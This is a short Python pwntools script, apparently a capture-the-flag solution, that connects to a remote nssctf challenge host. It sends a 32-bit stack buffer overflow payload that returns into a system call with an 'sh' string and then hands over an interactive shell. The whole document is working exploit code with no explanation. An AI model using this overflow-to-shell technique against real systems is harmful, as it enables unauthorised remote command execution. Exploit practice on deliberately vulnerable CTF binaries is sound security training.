from pwn import *

context(arch = 'i386', os = 'linux', log_level = 'debug')
p = remote('node5.anna.nssctf.cn', '21799')
call_system = 0x08048529
sh_ = 0x08048670

payload = flat(b'a' * (0x18 + 4), p32(call_system), p32(sh_))

p.sendline(payload)
p.interactive()